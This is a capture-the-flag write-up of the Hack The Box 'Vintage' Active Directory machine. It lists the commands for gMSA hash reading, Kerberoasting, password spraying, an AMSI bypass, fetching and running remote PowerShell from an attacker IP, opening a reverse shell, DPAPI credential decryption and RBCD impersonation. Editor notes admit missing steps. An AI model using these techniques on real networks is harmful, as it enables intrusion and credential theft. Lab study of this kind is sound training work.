---
layout: writeup
title: "Vintage"
subtitle: "How Kerberos-only authentication, pre-created computer accounts, and gMSA abuse lead to a full domain compromise."
description: "A Hack The Box case study on pre-created computer accounts, gMSA password abuse, targeted Kerberoasting, AMSI/ETW bypass, DPAPI credential decryption, and RBCD."
permalink: /writeups/vintage/
date: 2026-12-06
platform: Hack The Box
os: Windows
tags: [Active Directory, Kerberos, gMSA, DPAPI, RBCD]
---

## Starting point

Vintage begins with provided credentials [Assumed Breach]

```bash
p.rosa / Rosaisbest123
```

We start with nmap

```bash
$ nmap -sC -sV -oA nmap/scan 10.129.231.205

  53/tcp   open  domain        Simple DNS Plus
  88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
  135/tcp  open  msrpc         Microsoft Windows RPC
  139/tcp  open  netbios-ssn   Microsoft Windows NetBIOS Session Service
  389/tcp  open  ldap          Lightweight Directory Access Protocol
  445/tcp  open  microsoft-ds  Microsoft Directory Services (tentative)
  464/tcp  open  kpasswd5      Kerberos Password Change (tentative)
  593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
  636/tcp  open  tcpwrapped    Expected LDAPS
  3268/tcp open  ldap          Global Catalog
  3269/tcp open  tcpwrapped    Expected Global Catalog over SSL/TLS
  5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
```

![nxc output showing NTLM:False]({{ '/assets/writeups/vintage/000.webp' | relative_url }})

NTLM is disabled (`NTLM:False`), so everything has to go through Kerberos. That means generating a krb5 config and a TGT first.

---

## 1. Kerberos Setup

### Generating krb5.conf

```bash
sudo nxc smb 10.129.231.205 -u p.rosa -p Rosaisbest123 -k --generate-krb5-file /etc/krb5.conf
export KRB5_CONFIG=/etc/krb5.conf
```

![krb5 generation output]({{ '/assets/writeups/vintage/001.webp' | relative_url }})

**Result:** `/etc/krb5.conf` written and `KRB5_CONFIG` set.

### Requesting a TGT

```bash
sudo nxc smb 10.129.231.205 -u p.rosa -p Rosaisbest123 -k --generate-tgt /tmp/p.rosa.ccache
export KRB5CCNAME=/tmp/p.rosa.ccache
```

![TGT generation output]({{ '/assets/writeups/vintage/002.webp' | relative_url }})

**Result:** TGT saved to `/tmp/p.rosa.ccache`.

---

## 2. User Enumeration via RID Brute

Read access to the IPC$ share lets us brute force RIDs to enumerate domain users.

```bash
nxc smb 10.129.231.205 -u p.rosa -p Rosaisbest123 -k --rid-brute | awk '/SidTypeUser/ {split($6,a,"\\"); print a[2]}' > users.txt
```

![RID brute output](/assets/writeups/vintage/img-001-003.png)

Remove the Administrator and computer accounts from the list, then review what's left:

```bash
cat users.txt
```

```
Administrator
Guest
krbtgt
DC01$
gMSA01$
FS01$
M.Rossi
R.Verdi
L.Bianchi
G.Viola
C.Neri
P.Rosa
svc_sql
svc_ldap
svc_ark
C.Neri_adm
L.Bianchi_adm
```

![users.txt contents]({{ '/assets/writeups/vintage/004.webp' | relative_url }})

**Result:** A clean list of 17 user accounts for spraying later.

---

## 3. Pre-Created Computer Account: FS01$

When a computer account is created as a "pre-Windows 2000 computer," its initial password is the lowercase computer name without the trailing `$`. The [TrustedSec writeup on pre-created computer accounts](https://www.trustedsec.com/blog/diving-into-precreated-computer-accounts/) covers this in detail.

![BloodHound showing FS01 in the PRE-WINDOWS 2000 COMPUTERS group]({{ '/assets/writeups/vintage/005.webp' | relative_url }})

So for `FS01$`, the password is `fs01`:

```bash
nxc smb 10.129.231.205 -u 'FS01$' -p fs01 -k
```

```
SMB  10.129.231.205  445  dc01  [+] vintage.htb\FS01$:fs01
```

![nxc successful auth for FS01$](/assets/writeups/vintage/img-002-006.png)

**Result:** Valid credentials for `FS01$`.

---

## 4. gMSA Password Read

BloodHound shows that `DOMAIN COMPUTERS` has `ReadGMSAPassword` over `GMSA01$`. That lets us read the gMSA's password (NT hash).

![BloodHound graph showing ReadGMSAPassword and GenericWrite edges](/assets/writeups/vintage/img-003-007.png)

**Result:** NT hash for `gMSA01$`:

```
c2a62f7969f0355adac95b40dda45d13
```

> [!note]
> The exact command used to read the gMSA password is not shown in the source. Add it before publishing.

---

## 5. Abusing GenericWrite on ServiceManagers

`GMSA01$` has `GenericWrite` over the `ServiceManagers` group, so we add it to the group:

```bash
bloodyAD --host dc01.vintage.htb --dc-ip 10.129.231.205 -d vintage.htb -u 'gmsa01$' -k add groupMember "ServiceManagers" 'gmsa01$'
```

```
[+] gmsa01$ added to ServiceManagers
```

![bloodyAD group add output](/assets/writeups/vintage/img-003-008.png)

Group membership only takes effect in a new ticket, so we request a fresh TGT:

```bash
nxc smb 10.129.231.205 -u 'gmsa01$' -H c2a62f7969f0355adac95b40dda45d13 -k --generate-tgt /tmp/gmsa01.ccache2
export KRB5CCNAME=/tmp/gmsa01.ccache2.ccache
```

![New TGT generation output](/assets/writeups/vintage/img-003-009.png)

**Result:** New TGT for `gmsa01$` that includes the `ServiceManagers` membership.

---

## 6. Targeted Kerberoasting: svc_sql

BloodHound shows `svc_sql` is disabled, and `ServiceManagers` has `GenericAll` over it. We can re-enable the account and set an SPN, which makes it Kerberoastable.

![BloodHound showing svc_sql disabled]({{ '/assets/writeups/vintage/010.webp' | relative_url }})

### Re-enabling the Account

```bash
bloodyAD --host dc01.vintage.htb --dc-ip 10.129.231.205 -d vintage.htb -u 'gmsa01$' -k remove uac svc_sql -f ACCOUNTDISABLE
```

```
[+] ['ACCOUNTDISABLE'] property flags removed from svc_sql's userAccountControl
```

### Setting the SPN

```bash
bloodyAD --host dc01.vintage.htb --dc-ip 10.129.231.205 -d vintage.htb -u 'gmsa01$' -k set object svc_sql servicePrincipalName -v 'HTTP/vintage.htb'
```

```
[+] svc_sql's servicePrincipalName has been updated
```

### Kerberoasting

```bash
nxc ldap 10.129.231.205 -u 'gmsa01$' -H c2a62f7969f0355adac95b40dda45d13 -k --kerberoasting krb.txt
```

![bloodyAD UAC and SPN changes, plus the Kerberoast hash](/assets/writeups/vintage/img-004-011.png)

**Result:** A `$krb5tgs$23$*svc_sql$VINTAGE.HTB$...` hash saved to `krb.txt`.

### Cracking the Hash

```bash
hashcat -m 13100 krb.txt <wordlist>
```

**Result:** `svc_sql:Zer0the0ne`

> [!note]
> The wordlist isn't shown in the source. Fill it in before publishing.

### Password Spray

Spraying the cracked password across the user list hits `C.Neri` and `svc_sql`:

```bash
nxc smb 10.129.231.205 -u users.txt -p 'Zer0the0ne' -k --continue-on-success
```

```
SMB  10.129.231.205  445  dc01  [+] vintage.htb\C.Neri:Zer0the0ne
SMB  10.129.231.205  445  dc01  [+] vintage.htb\svc_sql:Zer0the0ne
```

![Password spray results](/assets/writeups/vintage/img-004-012.png)

`C.Neri` is a member of **Remote Management Users**, so WinRM access is possible.

![BloodHound showing C.NERI MemberOf Remote Management Users]({{ '/assets/writeups/vintage/013.webp' | relative_url }})

---

## 7. Initial Shell as C.Neri

```bash
evil-winrm -i 10.129.231.205 -r VINTAGE.HTB -K /tmp/c.neri.ccache
```

![evil-winrm connection as C.Neri]({{ '/assets/writeups/vintage/014.webp' | relative_url }})

**Result:** WinRM shell as `C.Neri`. Evil-WinRM is a network logon, so the shell is not fully interactive. That matters in the next steps.

> [!note]
> The command that generated `/tmp/c.neri.ccache` is not shown in the source. Add it before publishing.

---

## 8. AMSI and ETW Bypass

### Why RunasCs.exe Failed

The usual route is `RunasCs.exe` for a fully interactive shell. Defender blocked it on upload:

```
Program 'RunasCs.exe' failed to run: Operation did not complete successfully because the file contains a virus or potentially unwanted software
```

![Defender blocking RunasCs.exe]({{ '/assets/writeups/vintage/015.webp' | relative_url }})

So we switch to `Invoke-RunasCs`, the PowerShell version, which runs in memory.

### Background

- **AMSI (Antimalware Scan Interface):** Scans PowerShell and .NET content before execution. It can be bypassed by forcing `amsiInitFailed()` to return true and patching `AmsiScanBuffer()` in `amsi.dll` and `clr.dll`.
- **ETW (Event Tracing for Windows):** Feeds telemetry to EDR tools, including Script Block Logging. It can be disabled in the current process by setting the internal `m_enabled` field of `System.Diagnostics.Eventing.EventProvider` to `0`.

At the PowerShell level, AMSI can be bypassed with Matt Graeber's reflection method. Once AMSI is down, other scripts run without obfuscation because Defender no longer scans them.

The PowerShell bypass payload was generated from [amsi.fail](https://amsi.fail), since the Defender version on this machine is outdated. More payloads are in the [S3cur3Th1sSh1t](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) and [V-i-x](https://github.com/V-i-x/AMSI-BYPASS) repositories.

> [!note]
> The encoded payload is not reproduced here. Generate your own at amsi.fail, since copying a public payload verbatim gets it signatured.

### Patching AMSI at the .NET Level

`Invoke-RunasCs` still fails until AMSI is also bypassed at the .NET level. Pull the patch script from the attacker machine. Save it with a `.txt` extension, or it gets flagged immediately:

```powershell
iex (new-object net.webclient).DownloadString('http://10.10.14.148:80/amsi_clr.txt')
```

The script takes a while to run.

**Result:** AMSI patched in `clr.dll`, so `Invoke-RunasCs` can run.

---

## 9. Interactive Shell with Invoke-RunasCs

On the attacker machine, start a web server for the scripts and a listener for the shell:

```bash
python3 -m http.server 80
rlwrap nc -lvnp 9001
```

From the Evil-WinRM session:

```powershell
iex (new-object net.webclient).DownloadString('http://10.10.14.148/Invoke-RunasCs.ps1'); Invoke-RunasCs -LogonType 9 -Username "C.Neri" -Password "Zer0the0ne" -Domain vintage.htb -Command powershell.exe -Remote 10.10.14.148:9001 -ForceProfile
```

![Invoke-RunasCs launched from Evil-WinRM, and the listener receiving the shell](/assets/writeups/vintage/img-008-016.png)

**Result:** Fully interactive PowerShell as `C.Neri` on the listener.

---

## 10. Stored Credentials

With the interactive shell, list the stored credentials:

```powershell
cmdkey /list
```

```
Currently stored credentials:

    Target: WindowsLive:target=virtualapp/didlogical
    Type: Generic
    User: 02eicexxucchzqre
    Local machine persistence

    Target: LegacyGeneric:target=admin_acc
    Type: Generic
    User: vintage\c.neri_adm
```

![cmdkey /list output]({{ '/assets/writeups/vintage/017.webp' | relative_url }})

**Result:** `LegacyGeneric:target=admin_acc` stores a credential for `c.neri_adm`. The password is DPAPI-protected, so we need to decrypt it.

---

## 11. DPAPI: Decrypting the Stored Credential

DPAPI master keys live in `AppData\Roaming\Microsoft\Protect\<SID>`. List that folder for `C.Neri`:

```powershell
ls -Force C:\Users\C.Neri\AppData\Roaming\Microsoft\Protect\S-1-5-21-4024337825-2033394866-2055507597-1115
```

The `Preferred` file and the master key files are base64-encoded for transfer:

```powershell
[Convert]::ToBase64String((Get-Content -Path "C:\Users\C.Neri\AppData\Roaming\Microsoft\Protect\S-1-5-21-4024337825-2033394866-2055507597-1115\Preferred" -Encoding Byte))
```

![Protect folder listing and base64 output]({{ '/assets/writeups/vintage/018.webp' | relative_url }})

On the attacker machine, decode the files:

```bash
echo '<base64 of Preferred>' | base64 -d > Preferred
echo '<base64 of 99cf4a1a-a552-4cf7-a8d7-aca2d6f7339b>' | base64 -d > 99cf4a1a-a552-4cf7-a8d7-aca2d6f7339b
echo '<base64 of 4dbf04d8-529b-4b4c-b4ae-8e875e4fe847>' | base64 -d > 4dbf04d8-529b-4b4c-b4ae-8e875e4fe847
```

![Decoding the files on Kali](/assets/writeups/vintage/img-009-019.png)

### Decrypting the Master Key

```bash
impacket-dpapi masterkey -file 99cf4a1a-a552-4cf7-a8d7-aca2d6f7339b -sid S-1-5-21-4024337825-2033394866-2055507597-1115 -password Zer0the0ne
```

```
Decrypted key with User Key (MD4 protected)
Decrypted key: 0xf8901b2125dd10209da9f66562df2e68e89a48cd0278b48a37f510df01418e68b283c61707f3935662443d81c0d352f1bc8055523bf65b2d763191ecd4e525a
```

![impacket-dpapi masterkey output]({{ '/assets/writeups/vintage/020.webp' | relative_url }})

The second master key (`4dbf04d8-...`) is decrypted the same way, but the credential uses `99cf4a1a-...`:

![impacket-dpapi masterkey output for the second key]({{ '/assets/writeups/vintage/021.webp' | relative_url }})

### Decrypting the Credential

```bash
impacket-dpapi credential -file Credential -key 0xf8901b2125dd10209da9f66562df2e68e89a48cd0278b48a37f510df01418e68b283c61707f3935662443d81c0d352f1bc8055523bf65b2d763191ecd4e525a
```

```
[CREDENTIAL]
LastWritten : 2024-06-07 15:08:23+00:00
Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000001 (CRED_TYPE_GENERIC)
Target      : LegacyGeneric:target=admin_acc
Username    : vintage\c.neri_adm
Unknown     : Uncr4ck4bl3P4ssW0rd0312
```

![impacket-dpapi credential output]({{ '/assets/writeups/vintage/022.webp' | relative_url }})

**Result:** `c.neri_adm:Uncr4ck4bl3P4ssW0rd0312`

> [!note]
> The path to the `Credential` file isn't shown in the source. Add it before publishing. The `-key` value wraps across lines in the source, so check it against the terminal.

---

## 12. Privilege Path: c.neri_adm to DelegatedAdmins

BloodHound shows `c.neri_adm` has `GenericWrite` and `AddSelf` over `DelegatedAdmins`, and that group has `AllowedToAct` on DC01.

![BloodHound showing C.NERI_ADM edges to DelegatedAdmins]({{ '/assets/writeups/vintage/023.webp' | relative_url }})

![BloodHound showing DelegatedAdmins AllowedToAct on DC01]({{ '/assets/writeups/vintage/024.webp' | relative_url }})

Trying to add `c.neri_adm` to the group fails because it's already a member. Checking first would have saved a step:

```bash
bloodyAD --host dc01.vintage.htb --dc-ip 10.129.231.205 -d vintage.htb -u c.neri_adm -p 'Uncr4ck4bl3P4ssW0rd0312' -k add groupMember DelegatedAdmins c.neri_adm
```

```
entryAlreadyExists ... The specified account name is already a member of the group.
```

![bloodyAD error showing existing membership](/assets/writeups/vintage/img-011-025.png)

So we add the computer account `FS01$` instead:

```bash
bloodyAD --host dc01.vintage.htb --dc-ip 10.129.231.205 -d vintage.htb -u c.neri_adm -p 'Uncr4ck4bl3P4ssW0rd0312' -k add groupMember DelegatedAdmins 'FS01$'
```

```
[+] FS01$ added to DelegatedAdmins
```

**Result:** `FS01$` is now in `DelegatedAdmins`.

---

## 13. RBCD Attack

### Getting a Ticket for FS01$

With `FS01$` in `DelegatedAdmins`, request a TGT using its password (`fs01`):

```bash
kinit -f 'fs01$'
klist
```

### Trying Administrator First

Impersonate Administrator with S4U2Self and S4U2Proxy:

```bash
getST.py -spn 'cifs/dc01.vintage.htb' -altservice 'HTTP/dc01.vintage.htb' -impersonate Administrator vintage.htb/'fs01$':'fs01'
export KRB5CCNAME=Administrator@HTTP_dc01.vintage.htb@VINTAGE.HTB.ccache
```

Passing this ticket didn't work, so impersonate another privileged account.

![FS01$ added to DelegatedAdmins, kinit/klist, and getST for Administrator](/assets/writeups/vintage/img-011-026.png)

### Impersonating L.Bianchi_adm

```bash
getST.py -spn 'cifs/dc01.vintage.htb' -altservice 'HTTP/dc01.vintage.htb' -impersonate L.BIANCHI_ADM vintage.htb/'fs01$':'fs01'
export KRB5CCNAME=L.BIANCHI_ADM@HTTP_dc01.vintage.htb@VINTAGE.HTB.ccache
```

### Connecting as L.Bianchi_adm

```bash
evil-winrm -i dc01.vintage.htb -r vintage.htb
```

![getST for L.BIANCHI_ADM and the evil-winrm session]({{ '/assets/writeups/vintage/027.webp' | relative_url }})

**Result:** WinRM shell on DC01 as `L.Bianchi_adm`.

> [!note]
> The RBCD configuration step (setting `msDS-AllowedToActOnBehalfOfOtherIdentity` on DC01 to point at `FS01$`) is not shown in the source. Add that command before publishing, or the chain has a gap.

---

## Attack Path

```
p.rosa (provided creds)
        │
        │  Kerberos-only domain → krb5.conf + TGT
        │  RID brute → users.txt
        ▼
FS01$ : fs01  (pre-created computer account)
        │
        │  ReadGMSAPassword
        ▼
gMSA01$ NT hash: c2a62f7969f0355adac95b40dda45d13
        │
        │  GenericWrite on ServiceManagers → re-enable svc_sql, set SPN
        ▼
Kerberoast svc_sql → cracked: Zer0the0ne
        │
        │  Password spray → C.Neri (Remote Management Users)
        ▼
WinRM as C.Neri → AMSI/ETW bypass → Invoke-RunasCs (interactive)
        │
        │  cmdkey → DPAPI decrypt
        ▼
c.neri_adm : Uncr4ck4bl3P4ssW0rd0312
        │
        │  GenericWrite / AddSelf → DelegatedAdmins
        │  Add FS01$ to DelegatedAdmins
        ▼
RBCD via S4U2Self + S4U2Proxy
        │
        ▼
L.Bianchi_adm → WinRM on DC01
```

---

## What is a Pre-Created Computer Account?

When an admin creates a computer object in AD and selects "pre-Windows 2000 computer," the password is set from the computer name rather than generated randomly. That's convenient for deployment, but the account keeps a predictable password until someone resets it. The TrustedSec writeup explains that the first successful authentication usually forces a change, so these accounts are most useful to attackers when they haven't been used yet.

## What is a gMSA?

A group Managed Service Account (gMSA) is an AD account whose password is generated and rotated by the domain. Only the principals listed in its `msDS-GroupMSAMembership` attribute can retrieve that password. If a low-privilege account is allowed to read the gMSA password, that account effectively controls the gMSA.

## What is RBCD?

Resource-Based Constrained Delegation lets a resource (here, DC01) decide which accounts may act on behalf of other users to it. It's configured in `msDS-AllowedToActOnBehalfOfOtherIdentity`. If an attacker controls a service account (`FS01$` here) that's allowed to delegate to DC01, S4U2Self and S4U2Proxy can produce a service ticket for any user, including privileged ones, to access DC01.

---

## Key Lessons

> Check group membership before adding a user to a group. The `entryAlreadyExists` error is harmless, but it hides whether the path you planned still works.

> Pre-created computer accounts often keep their predictable password. Always test `<computername-lowercase>` as the password when you find one.

> Group membership changes only apply to new tickets. Request a fresh TGT after each change.

> Defender blocks known tools on upload, but `Invoke-RunasCs` runs in memory. Patch AMSI before running it.

> DPAPI-protected credentials are only as safe as the master key's protection. The user's own password decrypts the master key.